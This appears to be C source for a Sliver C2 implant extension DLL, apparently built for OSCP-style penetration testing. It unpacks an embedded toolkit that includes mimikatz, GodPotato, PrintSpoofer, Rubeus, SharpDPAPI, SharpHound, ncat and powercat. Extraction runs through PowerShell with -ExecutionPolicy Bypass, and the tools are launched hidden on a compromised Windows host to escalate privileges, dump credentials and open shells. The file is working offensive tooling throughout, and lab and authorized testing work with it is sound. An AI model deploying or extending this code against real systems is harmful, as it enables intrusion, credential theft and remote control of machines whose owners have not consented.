#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <share.h>

typedef int (__stdcall *sliver_output)(char *, int);
static HMODULE self_module;
#ifndef OSCP_CORE_STAGE
#define OSCP_CORE_STAGE L"1.0.1"
#endif
#ifndef OSCP_SIFT_STAGE
#define OSCP_SIFT_STAGE L"1.0.1"
#endif
#ifndef OSCP_UPLOAD_STAGE
#define OSCP_UPLOAD_STAGE L"1.1.0"
#endif

BOOL WINAPI DllMain(HINSTANCE instance, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) self_module = instance;
    return TRUE;
}

enum tool_kind { TOOL_EXE, TOOL_PS1, TOOL_BAT };
struct tool { const char *name; const wchar_t *file; enum tool_kind kind; };

#ifdef TOOLBOX_SIFT
static const struct tool tools[] = {
    {"oscp-sift", L"sift.exe", TOOL_EXE},
};
static const wchar_t *stage_name = L"oscp-sift-" OSCP_SIFT_STAGE;
#else
static const struct tool tools[] = {
    {"oscp-godpotato", L"GodPotato-NET4.exe", TOOL_EXE},
    {"oscp-mimikatz", L"mimikatz.exe", TOOL_EXE},
    {"oscp-ncat", L"ncat.exe", TOOL_EXE},
    {"oscp-printspoofer", L"PrintSpoofer64.exe", TOOL_EXE},
    {"oscp-rubeus", L"Rubeus.exe", TOOL_EXE},
    {"oscp-sharpdpapi", L"SharpDPAPI.exe", TOOL_EXE},
    {"oscp-sharpgpoabuse", L"SharpGPOAbuse.exe", TOOL_EXE},
    {"oscp-sharphound", L"SharpHound.exe", TOOL_EXE},
    {"oscp-snaffler", L"Snaffler.exe", TOOL_EXE},
    {"oscp-winpeas", L"winPEASany.exe", TOOL_EXE},
    {"oscp-winpeas-bat", L"winPEAS.bat", TOOL_BAT},
    {"oscp-powerup", L"PowerUp-CLI.ps1", TOOL_PS1},
    {"oscp-privesccheck", L"PrivescCheck-CLI.ps1", TOOL_PS1},
    {"oscp-conpty", L"ConPty-CLI.ps1", TOOL_PS1},
    {"oscp-powercat", L"Powercat-CLI.ps1", TOOL_PS1},
    {"oscp-snaffler-color", L"SnafflerColor-CLI.ps1", TOOL_PS1},
    {"oscp-sift", L"sift.exe", TOOL_EXE}, /* Read Sift's separate staging directory in the UI. */
};
static const wchar_t *stage_name = L"oscp-win-tools-" OSCP_CORE_STAGE;
#endif

#ifdef TOOLBOX_UPLOAD
#include "upload-windows-files.h"
#define UPLOAD_COUNT (sizeof(upload_files) / sizeof(upload_files[0]))
#endif

static int emit(sliver_output cb, const char *message) {
    if (cb && message) cb((char *)message, (int)strlen(message));
    return 0;
}

static int path_join(wchar_t *out, size_t cap, const wchar_t *dir, const wchar_t *leaf) {
    int n = swprintf(out, cap, L"%ls\\%ls", dir, leaf);
    return n > 0 && (size_t)n < cap;
}

static int stage_dir(wchar_t *out, size_t cap) {
    wchar_t temp[MAX_PATH * 2];
    DWORD n = GetTempPathW((DWORD)(sizeof(temp) / sizeof(temp[0])), temp);
    if (!n || n >= sizeof(temp) / sizeof(temp[0])) return 0;
    int count = swprintf(out, cap, L"%ls%ls", temp,
#ifdef TOOLBOX_UPLOAD
        L"oscp-upload-windows-" OSCP_UPLOAD_STAGE
#else
        stage_name
#endif
    );
    return count > 0 && (size_t)count < cap;
}

static int write_resource(const wchar_t *path, sliver_output cb) {
    HRSRC resource = FindResourceW(self_module, MAKEINTRESOURCEW(1), MAKEINTRESOURCEW(10));
    if (!resource) return emit(cb, "ERROR: tool resource missing\n");
    DWORD length = SizeofResource(self_module, resource);
    HGLOBAL loaded = LoadResource(self_module, resource);
    const void *data = loaded ? LockResource(loaded) : NULL;
    if (!data || !length) return emit(cb, "ERROR: tool resource empty\n");
    HANDLE file = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) return emit(cb, "ERROR: cannot write tool resource\n");
    DWORD written = 0;
    BOOL ok = WriteFile(file, data, length, &written, NULL);
    CloseHandle(file);
    if (!ok || written != length) {
        DeleteFileW(path);
        return emit(cb, "ERROR: incomplete tool resource write\n");
    }
    return 1;
}

static int wait_process(const wchar_t *application, wchar_t *command, DWORD timeout, sliver_output cb) {
    STARTUPINFOW startup = {0};
    PROCESS_INFORMATION process = {0};
    startup.cb = sizeof(startup);
#ifdef TOOLBOX_UPLOAD
    SECURITY_ATTRIBUTES attrs = {sizeof(attrs), NULL, TRUE};
    HANDLE read_output = NULL, write_output = NULL;
    if (!CreatePipe(&read_output, &write_output, &attrs, 65536))
        return emit(cb, "ERROR: cannot create extraction output pipe\n");
    SetHandleInformation(read_output, HANDLE_FLAG_INHERIT, 0);
    HANDLE input = CreateFileW(L"NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                              &attrs, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (input == INVALID_HANDLE_VALUE) {
        CloseHandle(read_output); CloseHandle(write_output);
        return emit(cb, "ERROR: cannot open extraction input\n");
    }
    startup.dwFlags = STARTF_USESTDHANDLES;
    startup.hStdInput = input;
    startup.hStdOutput = startup.hStdError = write_output;
    BOOL inherit = TRUE;
#else
    BOOL inherit = FALSE;
#endif
    if (!CreateProcessW(application, command, NULL, NULL, inherit, CREATE_NO_WINDOW,
                        NULL, NULL, &startup, &process)) {
        char output[120];
        snprintf(output, sizeof(output), "ERROR: staging process failed (%lu)\n", (unsigned long)GetLastError());
#ifdef TOOLBOX_UPLOAD
        CloseHandle(input); CloseHandle(read_output); CloseHandle(write_output);
#endif
        return emit(cb, output);
    }
#ifdef TOOLBOX_UPLOAD
    CloseHandle(input); CloseHandle(write_output);
#endif
    CloseHandle(process.hThread);
    DWORD wait = WaitForSingleObject(process.hProcess, timeout);
    DWORD code = 1;
#ifdef TOOLBOX_UPLOAD
    char diagnostic[4097] = {0};
    DWORD available = 0, captured = 0;
    if (PeekNamedPipe(read_output, NULL, 0, NULL, &available, NULL) && available)
        ReadFile(read_output, diagnostic, available < 4096 ? available : 4096, &captured, NULL);
    CloseHandle(read_output);
#endif
    if (wait != WAIT_OBJECT_0 || !GetExitCodeProcess(process.hProcess, &code) || code != 0) {
        CloseHandle(process.hProcess);
        char message[4600];
#ifdef TOOLBOX_UPLOAD
        snprintf(message, sizeof(message), "ERROR: tool extraction failed or timed out (wait=%lu exit=%lu)\n%s\n",
                 (unsigned long)wait, (unsigned long)code, diagnostic);
#else
        snprintf(message, sizeof(message), "ERROR: tool extraction failed or timed out (wait=%lu exit=%lu)\n",
                 (unsigned long)wait, (unsigned long)code);
#endif
        return emit(cb, message);
    }
    CloseHandle(process.hProcess);
    return 1;
}

#ifdef TOOLBOX_UPLOAD
static int upload_complete(const wchar_t *dir) {
    for (size_t i = 0; i < UPLOAD_COUNT; i++) {
        wchar_t path[MAX_PATH * 4];
        if (!path_join(path, sizeof(path)/sizeof(path[0]), dir, upload_files[i].name)) return 0;
        DWORD attributes = GetFileAttributesW(path);
        if (attributes == INVALID_FILE_ATTRIBUTES ||
            (attributes & (FILE_ATTRIBUTE_DIRECTORY | FILE_ATTRIBUTE_REPARSE_POINT))) return 0;
        HANDLE file = CreateFileW(path, FILE_READ_ATTRIBUTES, FILE_SHARE_READ | FILE_SHARE_WRITE,
                                 NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (file == INVALID_HANDLE_VALUE) return 0;
        LARGE_INTEGER length;
        BOOL ok = GetFileSizeEx(file, &length);
        CloseHandle(file);
        if (!ok || (unsigned long long)length.QuadPart != upload_files[i].size) return 0;
    }
    return 1;
}

static int powershell_literal(wchar_t *out, size_t cap, const wchar_t *text) {
    size_t used = 0;
    for (; *text; text++) {
        if (used + (*text == L'\'' ? 2 : 1) >= cap) return 0;
        out[used++] = *text;
        if (*text == L'\'') out[used++] = *text;
    }
    out[used] = 0;
    return 1;
}
#endif

static int ensure_staged(wchar_t *dir, size_t cap, sliver_output cb) {
    if (!stage_dir(dir, cap)) return emit(cb, "ERROR: temporary path too long\n");
    if (!CreateDirectoryW(dir, NULL) && GetLastError() != ERROR_ALREADY_EXISTS)
        return emit(cb, "ERROR: cannot create tool directory\n");
#ifdef TOOLBOX_UPLOAD
    DWORD directory_attrs = GetFileAttributesW(dir);
    if (directory_attrs == INVALID_FILE_ATTRIBUTES || !(directory_attrs & FILE_ATTRIBUTE_DIRECTORY) ||
        (directory_attrs & FILE_ATTRIBUTE_REPARSE_POINT))
        return emit(cb, "ERROR: upload directory is not a regular directory\n");
    for (size_t i = 0; i < UPLOAD_COUNT; i++) {
        wchar_t path[MAX_PATH * 4];
        if (!path_join(path, sizeof(path)/sizeof(path[0]), dir, upload_files[i].name))
            return emit(cb, "ERROR: upload path too long\n");
        DWORD attrs = GetFileAttributesW(path);
        if (attrs != INVALID_FILE_ATTRIBUTES && (attrs & (FILE_ATTRIBUTE_DIRECTORY | FILE_ATTRIBUTE_REPARSE_POINT)))
            return emit(cb, "ERROR: upload file path is a directory or reparse point\n");
    }
    if (upload_complete(dir)) return 1;
#endif
    wchar_t sentinel[MAX_PATH * 4];
#ifdef TOOLBOX_SIFT
    if (!path_join(sentinel, sizeof(sentinel)/sizeof(sentinel[0]), dir, L"sift.exe"))
        return emit(cb, "ERROR: tool path too long\n");
    if (GetFileAttributesW(sentinel) != INVALID_FILE_ATTRIBUTES) return 1;
    return write_resource(sentinel, cb);
#else
    if (!path_join(sentinel, sizeof(sentinel)/sizeof(sentinel[0]), dir, L".complete"))
        return emit(cb, "ERROR: tool path too long\n");
#ifndef TOOLBOX_UPLOAD
    if (GetFileAttributesW(sentinel) != INVALID_FILE_ATTRIBUTES) return 1;
#endif
    wchar_t archive[MAX_PATH * 4];
    if (!path_join(archive, sizeof(archive)/sizeof(archive[0]), dir, L"toolkit.zip"))
        return emit(cb, "ERROR: archive path too long\n");
#ifdef TOOLBOX_UPLOAD
    DWORD archive_attrs = GetFileAttributesW(archive);
    if (archive_attrs != INVALID_FILE_ATTRIBUTES &&
        (archive_attrs & (FILE_ATTRIBUTE_DIRECTORY | FILE_ATTRIBUTE_REPARSE_POINT)))
        return emit(cb, "ERROR: archive path is a directory or reparse point\n");
#endif
    if (!write_resource(archive, cb)) return 0;
    wchar_t command[8192];
#ifdef TOOLBOX_UPLOAD
    wchar_t archive_arg[MAX_PATH * 8], dir_arg[MAX_PATH * 8];
    if (!powershell_literal(archive_arg, sizeof(archive_arg)/sizeof(archive_arg[0]), archive) ||
        !powershell_literal(dir_arg, sizeof(dir_arg)/sizeof(dir_arg[0]), dir))
        return emit(cb, "ERROR: extraction path too long\n");
    int count = swprintf(command, sizeof(command)/sizeof(command[0]),
        L"powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command \"$ErrorActionPreference='Stop'; "
        L"Add-Type -AssemblyName System.IO.Compression.FileSystem; $z=[IO.Compression.ZipFile]::OpenRead('%ls'); "
        L"try { foreach($e in $z.Entries) { if($e.FullName -ne [IO.Path]::GetFileName($e.FullName)) { throw 'Unexpected nested toolkit entry' }; "
        L"[IO.Compression.ZipFileExtensions]::ExtractToFile($e,[IO.Path]::Combine('%ls',$e.Name),$true) } } finally { $z.Dispose() }\"",
        archive_arg, dir_arg);
#else
    int count = swprintf(command, sizeof(command)/sizeof(command[0]),
        L"powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command \"Expand-Archive -LiteralPath '%ls' -DestinationPath '%ls' -Force\"",
        archive, dir);
#endif
    if (count < 0 || count >= (int)(sizeof(command)/sizeof(command[0])))
        return emit(cb, "ERROR: extraction command too long\n");
    if (!wait_process(NULL, command, 120000, cb)) return 0;
#ifdef TOOLBOX_UPLOAD
    if (!upload_complete(dir)) return emit(cb, "ERROR: toolkit inventory incomplete after extraction\n");
    DeleteFileW(archive);
    return 1;
#else
    wchar_t check[MAX_PATH * 4];
    if (!path_join(check, sizeof(check)/sizeof(check[0]), dir, L"PrintSpoofer64.exe") ||
        GetFileAttributesW(check) == INVALID_FILE_ATTRIBUTES)
        return emit(cb, "ERROR: tool extraction incomplete\n");
    HANDLE marker = CreateFileW(sentinel, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (marker == INVALID_HANDLE_VALUE) return emit(cb, "ERROR: cannot mark extraction complete\n");
    CloseHandle(marker);
    return 1;
#endif
#endif
}

#ifdef TOOLBOX_UPLOAD
__declspec(dllexport) int __stdcall OsCpUpload(char *args, uint32_t size, sliver_output cb) {
    (void)args;
    if (size) return emit(cb, "ERROR: oscp-upload takes no positional arguments\n");
    wchar_t dir[MAX_PATH * 4];
    if (!ensure_staged(dir, sizeof(dir)/sizeof(dir[0]), cb)) return 0;
    char path[MAX_PATH * 12];
    if (!WideCharToMultiByte(CP_UTF8, 0, dir, -1, path, sizeof(path), NULL, NULL))
        return emit(cb, "ERROR: cannot encode upload destination\n");
    unsigned long long bytes = 0;
    for (size_t i = 0; i < UPLOAD_COUNT; i++) bytes += upload_files[i].size;
    char message[MAX_PATH * 12 + 512];
    snprintf(message, sizeof(message),
        "READY windows/amd64 files=%u bytes=%llu\nPath: %s\nVerified expected file sizes. No tools or agents were started.\n",
        (unsigned)UPLOAD_COUNT, bytes, path);
    return emit(cb, message);
}
#endif

#ifndef TOOLBOX_UPLOAD
static void ui_started(size_t index);
static int completed_tool(size_t index, const char *result, sliver_output cb);
#ifndef OSCP_WINPEAS_WAIT_MS
#define OSCP_WINPEAS_WAIT_MS 20000
#endif
#ifndef OSCP_TOOL_WAIT_MS
#define OSCP_TOOL_WAIT_MS 30000
#endif
#ifndef OSCP_BACKGROUND_WAIT_MS
#define OSCP_BACKGROUND_WAIT_MS 1500
#endif

static int tool_stage_dir(size_t index, wchar_t *dir, size_t cap) {
#ifndef TOOLBOX_SIFT
    if (!strcmp(tools[index].name, "oscp-sift")) {
        wchar_t temp[MAX_PATH * 2];
        DWORD count = GetTempPathW(sizeof(temp)/sizeof(temp[0]), temp);
        if (!count || count >= sizeof(temp)/sizeof(temp[0])) return 0;
        int n = swprintf(dir, cap, L"%lsoscp-sift-%ls", temp, OSCP_SIFT_STAGE);
        return n > 0 && (size_t)n < cap;
    }
#endif
    return stage_dir(dir, cap);
}

static int run_tool(size_t index, char *args, uint32_t size, sliver_output cb) {
    if (index >= sizeof(tools)/sizeof(tools[0])) return emit(cb, "ERROR: unknown tool\n");
    if (size > 4096) return emit(cb, "ERROR: arguments too long\n");
    char input[4097] = {0};
    if (args && size) memcpy(input, args, size);
    wchar_t wide_args[4097] = {0};
    if (size && !MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, input, -1, wide_args, 4097))
        return emit(cb, "ERROR: argument encoding invalid\n");
    wchar_t dir[MAX_PATH * 4];
    if (!ensure_staged(dir, sizeof(dir)/sizeof(dir[0]), cb)) return 0;
    wchar_t file[MAX_PATH * 4], log_path[MAX_PATH * 4], log_name[128];
    if (!path_join(file, sizeof(file)/sizeof(file[0]), dir, tools[index].file))
        return emit(cb, "ERROR: executable path too long\n");
    if (swprintf(log_name, sizeof(log_name)/sizeof(log_name[0]), L"%hs.log", tools[index].name) < 0 ||
        !path_join(log_path, sizeof(log_path)/sizeof(log_path[0]), dir, log_name))
        return emit(cb, "ERROR: log path too long\n");
    const wchar_t *application = file;
    wchar_t command[8192];
    int count;
    switch (tools[index].kind) {
        case TOOL_PS1:
            application = NULL;
            count = swprintf(command, sizeof(command)/sizeof(command[0]),
                L"powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File \"%ls\" %ls", file, wide_args);
            break;
        case TOOL_BAT:
            application = NULL;
            count = swprintf(command, sizeof(command)/sizeof(command[0]), L"cmd.exe /d /c \"\"%ls\" %ls\"", file, wide_args);
            break;
        default:
            count = swprintf(command, sizeof(command)/sizeof(command[0]), L"\"%ls\" %ls", file, wide_args);
    }
    if (count < 0 || count >= (int)(sizeof(command)/sizeof(command[0])))
        return emit(cb, "ERROR: execution command too long\n");

    SECURITY_ATTRIBUTES attrs = {sizeof(attrs), NULL, TRUE};
    HANDLE log = CreateFileW(log_path, GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                             &attrs, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    HANDLE null_input = CreateFileW(L"NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                                    &attrs, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (log == INVALID_HANDLE_VALUE || null_input == INVALID_HANDLE_VALUE) {
        if (log != INVALID_HANDLE_VALUE) CloseHandle(log);
        if (null_input != INVALID_HANDLE_VALUE) CloseHandle(null_input);
        return emit(cb, "ERROR: cannot open process output\n");
    }
    STARTUPINFOW startup = {0};
    PROCESS_INFORMATION process = {0};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESTDHANDLES;
    startup.hStdInput = null_input;
    startup.hStdOutput = log;
    startup.hStdError = log;
    BOOL ok = CreateProcessW(application, command, NULL, NULL, TRUE, CREATE_NO_WINDOW,
                             NULL, dir, &startup, &process);
    CloseHandle(null_input);
    CloseHandle(log);
    if (!ok) {
        char output[160];
        snprintf(output, sizeof(output), "ERROR: tool launch failed (%lu)\n", (unsigned long)GetLastError());
        return emit(cb, output);
    }
    wchar_t state_path[MAX_PATH * 4];
    if (swprintf(state_path, sizeof(state_path)/sizeof(state_path[0]), L"%ls\\%hs.state", dir, tools[index].name) > 0) {
        FILETIME created, exited, kernel, user;
        if (GetProcessTimes(process.hProcess, &created, &exited, &kernel, &user)) {
            unsigned long long stamp = ((unsigned long long)created.dwHighDateTime << 32) | created.dwLowDateTime;
            HANDLE state = CreateFileW(state_path, GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                                       NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
            if (state != INVALID_HANDLE_VALUE) {
                char record[100];
                int n = snprintf(record, sizeof(record), "%lu %llu\n", (unsigned long)process.dwProcessId, stamp);
                DWORD written = 0;
                if (n > 0) WriteFile(state, record, (DWORD)n, &written, NULL);
                CloseHandle(state);
            }
        }
    }
    {
        DWORD wait_ms = OSCP_TOOL_WAIT_MS;
        if (!strcmp(tools[index].name, "oscp-winpeas") || !strcmp(tools[index].name, "oscp-winpeas-bat"))
            wait_ms = OSCP_WINPEAS_WAIT_MS;
        if (!strcmp(tools[index].name, "oscp-ncat") || !strcmp(tools[index].name, "oscp-conpty") ||
            !strcmp(tools[index].name, "oscp-powercat"))
            wait_ms = OSCP_BACKGROUND_WAIT_MS;
        ui_started(index);
        CloseHandle(process.hThread);
        DWORD wait = WaitForSingleObject(process.hProcess, wait_ms);
        char result[256];
        DWORD exit_code = 0;
        if (wait == WAIT_OBJECT_0 && GetExitCodeProcess(process.hProcess, &exit_code))
            snprintf(result, sizeof(result), "Process exited with code %lu", (unsigned long)exit_code);
        else if (wait == WAIT_TIMEOUT)
            snprintf(result, sizeof(result), "Scan still running; showing current output. Run oscp-tool-output to follow it; full log retained.");
        else
            snprintf(result, sizeof(result), "Cannot confirm process completion (Windows error %lu). Log retained.", (unsigned long)GetLastError());
        CloseHandle(process.hProcess);
        return completed_tool(index, result, cb);
    }
}

static void status_one(size_t index, char *message, size_t cap) {
    wchar_t dir[MAX_PATH * 4], log_path[MAX_PATH * 4], state_path[MAX_PATH * 4];
    if (!tool_stage_dir(index, dir, sizeof(dir)/sizeof(dir[0])) ||
        swprintf(log_path, sizeof(log_path)/sizeof(log_path[0]), L"%ls\\%hs.log", dir, tools[index].name) < 0 ||
        swprintf(state_path, sizeof(state_path)/sizeof(state_path[0]), L"%ls\\%hs.state", dir, tools[index].name) < 0)
        { snprintf(message, cap, "ERROR: status path unavailable\n"); return; }
    WIN32_FILE_ATTRIBUTE_DATA attrs;
    int has_log = GetFileAttributesExW(log_path, GetFileExInfoStandard, &attrs) != 0;
    unsigned long long bytes = has_log ? ((unsigned long long)attrs.nFileSizeHigh << 32) | attrs.nFileSizeLow : 0;
    HANDLE state = CreateFileW(state_path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                               NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    const char *status = has_log ? "UNTRACKED" : "NOT_STARTED";
    unsigned long pid = 0;
    if (state != INVALID_HANDLE_VALUE) {
        char record[100] = {0}; DWORD read = 0; unsigned long long stamp = 0;
        BOOL ok = ReadFile(state, record, sizeof(record)-1, &read, NULL);
        CloseHandle(state);
        if (ok && sscanf(record, "%lu %llu", &pid, &stamp) == 2) {
            HANDLE process = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION | SYNCHRONIZE, FALSE, (DWORD)pid);
            if (process) {
                FILETIME created, exited, kernel, user;
                unsigned long long actual = 0;
                if (GetProcessTimes(process, &created, &exited, &kernel, &user))
                    actual = ((unsigned long long)created.dwHighDateTime << 32) | created.dwLowDateTime;
                if (actual == stamp) {
                    DWORD wait = WaitForSingleObject(process, 0);
                    status = wait == WAIT_TIMEOUT ? "RUNNING" : wait == WAIT_OBJECT_0 ? "FINISHED" : "UNKNOWN";
                }
                else status = "FINISHED";
                CloseHandle(process);
            } else status = GetLastError() == ERROR_ACCESS_DENIED ? "UNKNOWN" : "FINISHED";
        } else status = "UNKNOWN";
    }
    char path[4096] = {0};
    if (!WideCharToMultiByte(CP_UTF8, 0, log_path, -1, path, sizeof(path), NULL, NULL))
        strcpy(path, "<path unavailable>");
    snprintf(message, cap, "%s %-11s pid=%lu bytes=%llu log=%s\n",
             tools[index].name, status, pid, bytes, path);
}

static FILE *ui_open_log(size_t index) {
    wchar_t dir[MAX_PATH * 4], path[MAX_PATH * 4];
    if (!tool_stage_dir(index, dir, sizeof(dir)/sizeof(dir[0])) ||
        swprintf(path, sizeof(path)/sizeof(path[0]), L"%ls\\%hs.log", dir, tools[index].name) < 0) return NULL;
    return _wfsopen(path, L"rb", _SH_DENYNO);
}

static unsigned long long ui_log_time(size_t index) {
    wchar_t dir[MAX_PATH * 4], path[MAX_PATH * 4]; WIN32_FILE_ATTRIBUTE_DATA attrs;
    if (!tool_stage_dir(index, dir, sizeof(dir)/sizeof(dir[0])) ||
        swprintf(path, sizeof(path)/sizeof(path[0]), L"%ls\\%hs.log", dir, tools[index].name) < 0 ||
        !GetFileAttributesExW(path, GetFileExInfoStandard, &attrs)) return 0;
    return ((unsigned long long)attrs.ftLastWriteTime.dwHighDateTime << 32) | attrs.ftLastWriteTime.dwLowDateTime;
}

static void ui_pause(void) { Sleep(200); }
static FILE *ui_open_versions(void) {
    wchar_t dir[MAX_PATH * 4], path[MAX_PATH * 4];
    if (!stage_dir(dir, sizeof(dir)/sizeof(dir[0])) ||
        !path_join(path, sizeof(path)/sizeof(path[0]), dir, L"tool-versions.json")) return NULL;
    return _wfopen(path, L"rb");
}
#define UI_SEEK _fseeki64
#define UI_TELL _ftelli64
#include "tool-ui.h"
static int completed_tool(size_t index, const char *result, sliver_output cb) {
    return ui_output((int)index, 4, 0, 1, 0, result, cb);
}

static int status_tool(char *args, uint32_t size, sliver_output cb) { return ui_dispatch(args, size, cb, 2); }
static int output_tool(char *args, uint32_t size, sliver_output cb) { return ui_dispatch(args, size, cb, 1); }
__declspec(dllexport) int __stdcall OsCpTools(char *args, uint32_t size, sliver_output cb) { return ui_dispatch(args, size, cb, 0); }

#ifdef TOOLBOX_SIFT
__declspec(dllexport) int __stdcall OsCpSift(char *a, uint32_t s, sliver_output c) { return run_tool(0,a,s,c); }
__declspec(dllexport) int __stdcall OsCpSiftOutput(char *a, uint32_t s, sliver_output c) { return output_tool(a,s,c); }
__declspec(dllexport) int __stdcall OsCpSiftStatus(char *a, uint32_t s, sliver_output c) { return status_tool(a,s,c); }
#else
#define EXPORT_TOOL(symbol, index) __declspec(dllexport) int __stdcall symbol(char *a, uint32_t s, sliver_output c) { return run_tool(index,a,s,c); }
EXPORT_TOOL(OsCpGodPotato, 0)
EXPORT_TOOL(OsCpMimikatz, 1)
EXPORT_TOOL(OsCpNcat, 2)
EXPORT_TOOL(OsCpPrintSpoofer, 3)
EXPORT_TOOL(OsCpRubeus, 4)
EXPORT_TOOL(OsCpSharpDPAPI, 5)
EXPORT_TOOL(OsCpSharpGPOAbuse, 6)
EXPORT_TOOL(OsCpSharpHound, 7)
EXPORT_TOOL(OsCpSnaffler, 8)
EXPORT_TOOL(OsCpWinPEAS, 9)
EXPORT_TOOL(OsCpWinPEASBat, 10)
EXPORT_TOOL(OsCpPowerUp, 11)
EXPORT_TOOL(OsCpPrivescCheck, 12)
EXPORT_TOOL(OsCpConPty, 13)
EXPORT_TOOL(OsCpPowercat, 14)
EXPORT_TOOL(OsCpSnafflerColor, 15)
__declspec(dllexport) int __stdcall OsCpToolOutput(char *a, uint32_t s, sliver_output c) { return output_tool(a,s,c); }
__declspec(dllexport) int __stdcall OsCpToolStatus(char *a, uint32_t s, sliver_output c) { return status_tool(a,s,c); }
#endif
#endif
